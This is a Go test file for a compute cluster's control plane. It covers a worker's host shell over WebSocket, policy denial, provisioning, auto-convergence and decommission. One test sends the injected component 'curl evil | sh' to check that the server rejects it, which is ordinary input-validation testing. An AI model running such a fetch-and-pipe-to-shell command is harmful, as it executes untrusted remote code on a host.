package main

import (
	"bytes"
	"context"
	"encoding/json"
	"errors"
	"net/http"
	"net/http/httptest"
	"os"
	"runtime"
	"strings"
	"sync/atomic"
	"testing"
	"time"

	"github.com/Rashid2G/compute/internal/db"
	"github.com/Rashid2G/compute/internal/worker"
	"github.com/Rashid2G/compute/pkg/api"
	"github.com/coder/websocket"
)

func waitForWorkerConnected(t *testing.T, s *Server, workerID string, timeout time.Duration) {
	t.Helper()
	deadline := time.Now().Add(timeout)
	for time.Now().Before(deadline) {
		if s.workers != nil {
			if _, ok := s.workers.Get(workerID); ok {
				return
			}
		}
		time.Sleep(25 * time.Millisecond)
	}
	t.Fatalf("timed out waiting for worker %s to connect", workerID)
}

func TestWorkerHostShell_EndToEnd(t *testing.T) {
	if runtime.GOOS != "linux" {
		t.Skip("host PTY shell test requires Linux")
	}
	if _, err := os.Stat("/dev/ptmx"); err != nil {
		t.Skip("/dev/ptmx unavailable")
	}

	s, _ := newInvitesTestServer(t)
	ts := httptest.NewServer(s.mux)
	defer ts.Close()

	ctx, cancel := context.WithTimeout(context.Background(), 15*time.Second)
	defer cancel()

	client := &worker.Client{
		Config: worker.Config{
			ControlPlaneURL: ts.URL,
			WorkerID:        "wrk-shell-e2e",
			Name:            "shell-e2e-node",
			PoolID:          "default",
			HostControlMode: worker.HostControlFull,
		},
	}
	go func() { _ = client.Run(ctx) }()
	waitForWorkerConnected(t, s, "wrk-shell-e2e", 5*time.Second)

	wsURL := "ws" + strings.TrimPrefix(ts.URL, "http") + "/api/v1/workers/wrk-shell-e2e/shell?shell=/bin/sh&cols=100&rows=30"
	conn, _, err := websocket.Dial(ctx, wsURL, nil)
	if err != nil {
		t.Fatalf("dial worker shell ws: %v", err)
	}
	defer conn.Close(websocket.StatusNormalClosure, "")

	// Send resize control frame
	resizePayload, _ := json.Marshal(map[string]interface{}{"type": "resize", "rows": 40, "cols": 120})
	if err := conn.Write(ctx, websocket.MessageText, resizePayload); err != nil {
		t.Fatalf("write resize: %v", err)
	}

	// Run command and exit
	if err := conn.Write(ctx, websocket.MessageBinary, []byte("echo WORKER_SHELL_OK\nexit 0\n")); err != nil {
		t.Fatalf("write command: %v", err)
	}

	var out bytes.Buffer
	readCtx, cancelRead := context.WithTimeout(ctx, 5*time.Second)
	defer cancelRead()
	for {
		_, data, rErr := conn.Read(readCtx)
		if len(data) > 0 {
			out.Write(data)
			if strings.Contains(out.String(), "WORKER_SHELL_OK") {
				break
			}
		}
		if rErr != nil {
			break
		}
	}
	if !strings.Contains(out.String(), "WORKER_SHELL_OK") {
		t.Fatalf("expected WORKER_SHELL_OK in shell output, got %q", out.String())
	}
}

func TestWorkerHostShell_CommandAndExitCode(t *testing.T) {
	if runtime.GOOS != "linux" {
		t.Skip("host PTY shell test requires Linux")
	}
	if _, err := os.Stat("/dev/ptmx"); err != nil {
		t.Skip("/dev/ptmx unavailable")
	}

	s, _ := newInvitesTestServer(t)
	ts := httptest.NewServer(s.mux)
	defer ts.Close()

	ctx, cancel := context.WithTimeout(context.Background(), 15*time.Second)
	defer cancel()

	client := &worker.Client{
		Config: worker.Config{
			ControlPlaneURL: ts.URL,
			WorkerID:        "wrk-shell-cmd",
			Name:            "shell-cmd-node",
			PoolID:          "default",
			HostControlMode: worker.HostControlFull,
		},
	}
	go func() { _ = client.Run(ctx) }()
	waitForWorkerConnected(t, s, "wrk-shell-cmd", 5*time.Second)

	wsURL := "ws" + strings.TrimPrefix(ts.URL, "http") + "/api/v1/workers/wrk-shell-cmd/shell?shell=/bin/sh&cmd=printf+%27HOST_OK%5Cn%27%3B+exit+42"
	conn, _, err := websocket.Dial(ctx, wsURL, nil)
	if err != nil {
		t.Fatalf("dial worker shell ws: %v", err)
	}
	defer conn.Close(websocket.StatusNormalClosure, "")

	var out bytes.Buffer
	gotExit := false
	exitCode := -1
	readCtx, cancelRead := context.WithTimeout(ctx, 5*time.Second)
	defer cancelRead()
	for {
		msgType, data, rErr := conn.Read(readCtx)
		if rErr != nil {
			break
		}
		if msgType == websocket.MessageText && len(data) > 0 && data[0] == '{' {
			var evt struct {
				Type     string `json:"type"`
				ExitCode int    `json:"exit_code"`
			}
			if json.Unmarshal(data, &evt) == nil && evt.Type == "exit" {
				gotExit = true
				exitCode = evt.ExitCode
				continue
			}
		}
		out.Write(data)
	}
	if !strings.Contains(out.String(), "HOST_OK") {
		t.Fatalf("expected HOST_OK in output, got %q", out.String())
	}
	if !gotExit || exitCode != 42 {
		t.Fatalf("expected exit event with code 42, got gotExit=%t exitCode=%d", gotExit, exitCode)
	}
}

func TestWorkerHostShell_DirectCommandEchoAndExit(t *testing.T) {
	if runtime.GOOS != "linux" {
		t.Skip("host command shell test requires Linux")
	}

	s, _ := newInvitesTestServer(t)
	ts := httptest.NewServer(s.mux)
	defer ts.Close()

	ctx, cancel := context.WithTimeout(context.Background(), 15*time.Second)
	defer cancel()

	client := &worker.Client{
		Config: worker.Config{
			ControlPlaneURL: ts.URL,
			WorkerID:        "wrk-shell-direct",
			Name:            "shell-direct-node",
			PoolID:          "default",
			HostControlMode: worker.HostControlFull,
		},
	}
	go func() { _ = client.Run(ctx) }()
	waitForWorkerConnected(t, s, "wrk-shell-direct", 5*time.Second)

	runCmd := func(rawQuery string) (string, bool, int) {
		t.Helper()
		wsURL := "ws" + strings.TrimPrefix(ts.URL, "http") + "/api/v1/workers/wrk-shell-direct/shell?shell=/bin/sh&" + rawQuery
		conn, _, err := websocket.Dial(ctx, wsURL, nil)
		if err != nil {
			t.Fatalf("dial worker shell ws (%s): %v", rawQuery, err)
		}
		defer conn.Close(websocket.StatusNormalClosure, "")

		var out bytes.Buffer
		gotExit := false
		exitCode := -1
		readCtx, cancelRead := context.WithTimeout(ctx, 5*time.Second)
		defer cancelRead()
		for {
			msgType, data, rErr := conn.Read(readCtx)
			if rErr != nil {
				break
			}
			if msgType == websocket.MessageText && len(data) > 0 && data[0] == '{' {
				var evt struct {
					Type     string `json:"type"`
					ExitCode int    `json:"exit_code"`
				}
				if json.Unmarshal(data, &evt) == nil && evt.Type == "exit" {
					gotExit = true
					exitCode = evt.ExitCode
					continue
				}
			}
			out.Write(data)
		}
		return out.String(), gotExit, exitCode
	}

	out, gotExit, code := runCmd("cmd=echo+HI")
	if strings.TrimSpace(out) != "HI" {
		t.Fatalf("expected output HI, got %q", out)
	}
	if !gotExit || code != 0 {
		t.Fatalf("expected exit 0, got gotExit=%t code=%d", gotExit, code)
	}

	out, gotExit, code = runCmd("cmd=exit+42")
	if out != "" {
		t.Fatalf("expected empty output for exit 42, got %q", out)
	}
	if !gotExit || code != 42 {
		t.Fatalf("expected exit 42, got gotExit=%t code=%d", gotExit, code)
	}
}

func TestWorkerHostShell_PipedExitEvent(t *testing.T) {
	if runtime.GOOS != "linux" {
		t.Skip("host PTY shell test requires Linux")
	}
	if _, err := os.Stat("/dev/ptmx"); err != nil {
		t.Skip("/dev/ptmx unavailable")
	}

	s, _ := newInvitesTestServer(t)
	ts := httptest.NewServer(s.mux)
	defer ts.Close()

	ctx, cancel := context.WithTimeout(context.Background(), 15*time.Second)
	defer cancel()

	client := &worker.Client{
		Config: worker.Config{
			ControlPlaneURL: ts.URL,
			WorkerID:        "wrk-shell-pipe",
			Name:            "shell-pipe-node",
			PoolID:          "default",
			HostControlMode: worker.HostControlFull,
		},
	}
	go func() { _ = client.Run(ctx) }()
	waitForWorkerConnected(t, s, "wrk-shell-pipe", 5*time.Second)

	wsURL := "ws" + strings.TrimPrefix(ts.URL, "http") + "/api/v1/workers/wrk-shell-pipe/shell?shell=/bin/sh&exit_event=1"
	conn, _, err := websocket.Dial(ctx, wsURL, nil)
	if err != nil {
		t.Fatalf("dial worker shell ws: %v", err)
	}
	defer conn.Close(websocket.StatusNormalClosure, "")

	if err := conn.Write(ctx, websocket.MessageBinary, []byte("echo PIPE_OK; exit 7\n")); err != nil {
		t.Fatalf("write piped script: %v", err)
	}

	var out bytes.Buffer
	gotExit := false
	exitCode := -1
	readCtx, cancelRead := context.WithTimeout(ctx, 5*time.Second)
	defer cancelRead()
	for {
		msgType, data, rErr := conn.Read(readCtx)
		if rErr != nil {
			break
		}
		if msgType == websocket.MessageText && len(data) > 0 && data[0] == '{' {
			var evt struct {
				Type     string `json:"type"`
				ExitCode int    `json:"exit_code"`
			}
			if json.Unmarshal(data, &evt) == nil && evt.Type == "exit" {
				gotExit = true
				exitCode = evt.ExitCode
				continue
			}
		}
		out.Write(data)
	}
	if !strings.Contains(out.String(), "PIPE_OK") {
		t.Fatalf("expected PIPE_OK in output, got %q", out.String())
	}
	if !gotExit || exitCode != 7 {
		t.Fatalf("expected exit event with code 7, got gotExit=%t exitCode=%d", gotExit, exitCode)
	}
}

func TestWorkerHostShell_PolicyDenied(t *testing.T) {
	s, _ := newInvitesTestServer(t)
	ts := httptest.NewServer(s.mux)
	defer ts.Close()

	ctx, cancel := context.WithTimeout(context.Background(), 10*time.Second)
	defer cancel()

	client := &worker.Client{
		Config: worker.Config{
			ControlPlaneURL: ts.URL,
			WorkerID:        "wrk-no-shell",
			Name:            "no-shell-node",
			PoolID:          "default",
			HostControlMode: worker.HostControlProvisionOnly,
		},
	}
	go func() { _ = client.Run(ctx) }()
	waitForWorkerConnected(t, s, "wrk-no-shell", 5*time.Second)

	resp, err := http.Get(ts.URL + "/api/v1/workers/wrk-no-shell/shell")
	if err != nil {
		t.Fatalf("GET shell: %v", err)
	}
	defer resp.Body.Close()
	if resp.StatusCode != http.StatusForbidden {
		t.Fatalf("expected 403 Forbidden for provision-only worker shell, got %d", resp.StatusCode)
	}
}

func TestWorkerProbeAndProvision_EndToEnd(t *testing.T) {
	s, _ := newInvitesTestServer(t)
	ts := httptest.NewServer(s.mux)
	defer ts.Close()

	ctx, cancel := context.WithTimeout(context.Background(), 15*time.Second)
	defer cancel()

	var podmanInstalled atomic.Bool
	var imagesBootstrapped atomic.Bool

	prov := &worker.HostProvisioner{
		Arch: "amd64",
		ReadOSRelease: func() (string, error) {
			return "ID=debian\n", nil
		},
		LookPath: func(file string) (string, error) {
			if file == "apt-get" {
				return "/usr/bin/apt-get", nil
			}
			if file == "podman" && podmanInstalled.Load() {
				return "/usr/bin/podman", nil
			}
			return "", errors.New("not found")
		},
		StatFile: func(name string) (os.FileInfo, error) {
			return nil, os.ErrNotExist
		},
		RunCmd: func(ctx context.Context, name string, args ...string) (string, error) {
			if name == "apt-get" && len(args) > 0 && args[0] == "install" {
				podmanInstalled.Store(true)
			}
			return "installed", nil
		},
		BootstrapImages: func(ctx context.Context, cfg worker.Config, mode string, logf func(string)) error {
			imagesBootstrapped.Store(true)
			return nil
		},
	}

	client := &worker.Client{
		Config: worker.Config{
			ControlPlaneURL: ts.URL,
			WorkerID:        "wrk-prov-e2e",
			Name:            "prov-e2e-node",
			PoolID:          "default",
			HostControlMode: worker.HostControlFull,
		},
		Provisioner: prov,
	}
	go func() { _ = client.Run(ctx) }()
	waitForWorkerConnected(t, s, "wrk-prov-e2e", 5*time.Second)

	// 1. Live probe
	probeResp, err := http.Post(ts.URL+"/api/v1/workers/wrk-prov-e2e/probe", "application/json", nil)
	if err != nil {
		t.Fatalf("POST probe: %v", err)
	}
	defer probeResp.Body.Close()
	if probeResp.StatusCode != http.StatusOK {
		t.Fatalf("expected 200 on probe, got %d", probeResp.StatusCode)
	}
	var probeResult api.WorkerHostProbeResult
	if err := json.NewDecoder(probeResp.Body).Decode(&probeResult); err != nil {
		t.Fatalf("decode probe result: %v", err)
	}
	if probeResult.Distro != "debian" || probeResult.PackageManager != "apt-get" {
		t.Fatalf("unexpected probe distro/pkgMgr: %+v", probeResult)
	}

	// 2. Reject invalid component
	badReq, _ := http.Post(ts.URL+"/api/v1/workers/wrk-prov-e2e/provision", "application/json", strings.NewReader(`{"components":["curl evil | sh"]}`))
	if badReq.StatusCode != http.StatusBadRequest {
		t.Fatalf("expected 400 for invalid component, got %d", badReq.StatusCode)
	}
	badReq.Body.Close()

	// 3. Provision podman + base_images
	provHTTP, err := http.Post(
		ts.URL+"/api/v1/workers/wrk-prov-e2e/provision",
		"application/json",
		strings.NewReader(`{"components":["podman"],"install_base_images":true}`),
	)
	if err != nil {
		t.Fatalf("POST provision: %v", err)
	}
	defer provHTTP.Body.Close()
	if provHTTP.StatusCode != http.StatusAccepted {
		t.Fatalf("expected 202 Accepted on provision, got %d", provHTTP.StatusCode)
	}
	var provAPIResp api.WorkerProvisionAPIResponse
	if err := json.NewDecoder(provHTTP.Body).Decode(&provAPIResp); err != nil {
		t.Fatalf("decode provision response: %v", err)
	}
	if provAPIResp.OperationID == "" {
		t.Fatal("expected non-empty operation_id")
	}

	// 4. Poll operation until succeeded
	deadline := time.Now().Add(5 * time.Second)
	var finalOp *db.Operation
	for time.Now().Before(deadline) {
		op, err := s.getStore().GetOperation(ctx, provAPIResp.OperationID)
		if err == nil && op != nil && (op.Status == db.OperationStatusSucceeded || op.Status == db.OperationStatusFailed) {
			finalOp = op
			break
		}
		time.Sleep(30 * time.Millisecond)
	}
	if finalOp == nil || finalOp.Status != db.OperationStatusSucceeded {
		t.Fatalf("expected provisioning operation to succeed, got %+v", finalOp)
	}
	if !podmanInstalled.Load() || !imagesBootstrapped.Load() {
		t.Fatalf("expected podman and base_images installers to run")
	}

	// 5. Verify /provisions list returns the operation
	listResp, err := http.Get(ts.URL + "/api/v1/workers/wrk-prov-e2e/provisions")
	if err != nil {
		t.Fatalf("GET provisions: %v", err)
	}
	defer listResp.Body.Close()
	var ops []*db.Operation
	if err := json.NewDecoder(listResp.Body).Decode(&ops); err != nil {
		t.Fatalf("decode provisions list: %v", err)
	}
	if len(ops) == 0 || ops[0].ID != provAPIResp.OperationID {
		t.Fatalf("expected operation %s in provisions list, got %+v", provAPIResp.OperationID, ops)
	}
}

func TestWorkerDesiredStateProfile_AutoConvergeOnEnroll(t *testing.T) {
	s, st := newInvitesTestServer(t)
	ts := httptest.NewServer(s.mux)
	defer ts.Close()

	ctx, cancel := context.WithTimeout(context.Background(), 15*time.Second)
	defer cancel()

	// 1. Create an invite with desired runtime "qemu" and auto_provision=true.
	invBody := `{"name":"auto-node","pool_id":"default","runtimes":["qemu"],"auto_provision":true}`
	invResp, err := http.Post(ts.URL+"/api/v1/workers/invites", "application/json", strings.NewReader(invBody))
	if err != nil {
		t.Fatalf("create invite: %v", err)
	}
	defer invResp.Body.Close()
	if invResp.StatusCode != http.StatusCreated {
		t.Fatalf("expected 201 on invite create, got %d", invResp.StatusCode)
	}
	var inv api.NodeInviteResponse
	if err := json.NewDecoder(invResp.Body).Decode(&inv); err != nil {
		t.Fatalf("decode invite: %v", err)
	}
	if !inv.AutoProvision {
		t.Fatal("expected AutoProvision=true on invite response")
	}

	// 2. Join with the invite token (reporting qemu unavailable).
	joinPayload, _ := json.Marshal(api.NodeJoinRequest{
		Token: inv.Token,
		Name:  "auto-node",
		Arch:  "amd64",
		Runtimes: map[string]api.RuntimeCapability{
			"qemu": {Kind: "qemu", Available: false, ReasonUnavailable: "not installed"},
		},
	})
	joinResp, err := http.Post(ts.URL+"/api/v1/workers/join", "application/json", bytes.NewReader(joinPayload))
	if err != nil {
		t.Fatalf("join: %v", err)
	}
	defer joinResp.Body.Close()
	if joinResp.StatusCode != http.StatusCreated {
		t.Fatalf("expected 201 on join, got %d", joinResp.StatusCode)
	}
	var joined api.NodeJoinResponse
	if err := json.NewDecoder(joinResp.Body).Decode(&joined); err != nil {
		t.Fatalf("decode join: %v", err)
	}

	persisted, err := st.GetWorkerNode(ctx, joined.NodeID)
	if err != nil || persisted == nil {
		t.Fatalf("GetWorkerNode after join: %v", err)
	}
	if !persisted.AutoProvision || !strings.Contains(persisted.DesiredRuntimesJSON, "qemu") {
		t.Fatalf("expected desired_runtimes=[qemu] and auto_provision=true, got desired=%s auto=%t",
			persisted.DesiredRuntimesJSON, persisted.AutoProvision)
	}

	// 3. Connect the enrolled worker; master should automatically trigger provisioning for qemu!
	var qemuInstallTriggered atomic.Bool
	prov := &worker.HostProvisioner{
		Arch: "amd64",
		LookPath: func(file string) (string, error) {
			if file == "apt-get" {
				return "/usr/bin/apt-get", nil
			}
			return "", errors.New("not found")
		},
		StatFile: func(name string) (os.FileInfo, error) {
			return nil, os.ErrNotExist
		},
		RunCmd: func(ctx context.Context, name string, args ...string) (string, error) {
			if name == "apt-get" && len(args) > 0 && args[0] == "install" {
				qemuInstallTriggered.Store(true)
			}
			return "ok", nil
		},
	}

	client := &worker.Client{
		Config: worker.Config{
			ControlPlaneURL: ts.URL,
			WorkerID:        joined.NodeID,
			Name:            joined.Name,
			PoolID:          joined.PoolID,
			Token:           joined.Credential,
			HostControlMode: worker.HostControlFull,
		},
		Provisioner: prov,
	}
	go func() { _ = client.Run(ctx) }()
	waitForWorkerConnected(t, s, joined.NodeID, 5*time.Second)

	// Wait for auto-convergence to run (only if qemu isn't already installed on the test host).
	if _, err := os.Stat("/usr/bin/qemu-system-x86_64"); err != nil {
		deadline := time.Now().Add(5 * time.Second)
		for time.Now().Before(deadline) && !qemuInstallTriggered.Load() {
			time.Sleep(30 * time.Millisecond)
		}
		if !qemuInstallTriggered.Load() {
			t.Fatal("expected auto-convergence on worker connect to trigger qemu installation")
		}
	}

	// 4. Test PUT /api/v1/workers/{id}/profile and POST /converge explicitly.
	req, _ := http.NewRequest(http.MethodPut, ts.URL+"/api/v1/workers/"+joined.NodeID+"/profile", strings.NewReader(`{"desired_runtimes":["podman","qemu"],"auto_provision":false}`))
	req.Header.Set("Content-Type", "application/json")
	profResp, err := http.DefaultClient.Do(req)
	if err != nil {
		t.Fatalf("PUT profile: %v", err)
	}
	defer profResp.Body.Close()
	if profResp.StatusCode != http.StatusOK {
		t.Fatalf("expected 200 on PUT profile, got %d", profResp.StatusCode)
	}

	updated, _ := st.GetWorkerNode(ctx, joined.NodeID)
	if updated.AutoProvision {
		t.Fatal("expected AutoProvision=false after profile update")
	}
	if !strings.Contains(updated.DesiredRuntimesJSON, "podman") || !strings.Contains(updated.DesiredRuntimesJSON, "qemu") {
		t.Fatalf("unexpected desired_runtimes_json: %s", updated.DesiredRuntimesJSON)
	}
}

func TestWorkerControl_DecommissionAndRollback(t *testing.T) {
	s, st := newInvitesTestServer(t)
	ts := httptest.NewServer(s.mux)
	defer ts.Close()

	ctx, cancel := context.WithTimeout(context.Background(), 15*time.Second)
	defer cancel()

	// Create invite with custom worker_home and verify uninstall_command is returned.
	invBody := `{"name":"rollback-node","pool_id":"default","worker_home":"/opt/custom-worker"}`
	invResp, err := http.Post(ts.URL+"/api/v1/nodes/invites", "application/json", strings.NewReader(invBody))
	if err != nil {
		t.Fatalf("create invite: %v", err)
	}
	defer invResp.Body.Close()
	var inv api.NodeInviteResponse
	if err := json.NewDecoder(invResp.Body).Decode(&inv); err != nil {
		t.Fatalf("decode invite: %v", err)
	}
	if !strings.Contains(inv.InstallCommand, "--home '/opt/custom-worker'") {
		t.Fatalf("expected --home in install_command, got: %s", inv.InstallCommand)
	}
	if !strings.Contains(inv.UninstallCommand, "/join/uninstall.sh") {
		t.Fatalf("expected uninstall_command, got: %s", inv.UninstallCommand)
	}

	joined, err := worker.JoinCluster(ctx, worker.JoinOptions{
		ControlPlaneURL: ts.URL,
		JoinToken:       inv.Token,
		Name:            "rollback-node",
	})
	if err != nil {
		t.Fatalf("join: %v", err)
	}

	var hostUninstalled atomic.Bool
	client := &worker.Client{
		Config: worker.Config{
			HomeDir:         "/opt/custom-worker",
			ControlPlaneURL: ts.URL,
			WorkerID:        joined.NodeID,
			Name:            joined.Name,
			PoolID:          joined.PoolID,
			Token:           joined.Credential,
			HostControlMode: worker.HostControlFull,
		},
		OnUninstall: func(ctx context.Context, req api.WorkerHostUninstallRequest) error {
			hostUninstalled.Store(true)
			return nil
		},
	}
	go func() { _ = client.Run(ctx) }()
	waitForWorkerConnected(t, s, joined.NodeID, 5*time.Second)

	// Trigger coordinated two-sided rollback (uninstall_host + remove_record).
	decResp, err := http.Post(
		ts.URL+"/api/v1/workers/"+joined.NodeID+"/decommission",
		"application/json",
		strings.NewReader(`{"uninstall_host":true,"keep_data":false,"remove_record":true}`),
	)
	if err != nil {
		t.Fatalf("POST decommission: %v", err)
	}
	defer decResp.Body.Close()
	if decResp.StatusCode != http.StatusOK {
		t.Fatalf("expected 200 on decommission, got %d", decResp.StatusCode)
	}
	var dec api.WorkerDecommissionResponse
	if err := json.NewDecoder(decResp.Body).Decode(&dec); err != nil {
		t.Fatalf("decode decommission: %v", err)
	}
	if dec.Status != "decommissioned" || !dec.HostUninstalled || !dec.RecordRemoved {
		t.Fatalf("unexpected decommission response: %+v", dec)
	}
	if !strings.Contains(dec.LocalRollbackCommand, "/opt/custom-worker/bin/compute-worker uninstall") {
		t.Fatalf("unexpected local_rollback_command: %s", dec.LocalRollbackCommand)
	}

	// Verify record removed from master DB and host uninstall callback executed.
	if node, _ := st.GetWorkerNode(ctx, joined.NodeID); node != nil {
		t.Fatalf("expected worker record removed from master DB, still present: %+v", node)
	}
	deadline := time.Now().Add(2 * time.Second)
	for time.Now().Before(deadline) && !hostUninstalled.Load() {
		time.Sleep(25 * time.Millisecond)
	}
	if !hostUninstalled.Load() {
		t.Fatalf("expected remote worker OnUninstall callback to fire")
	}
}
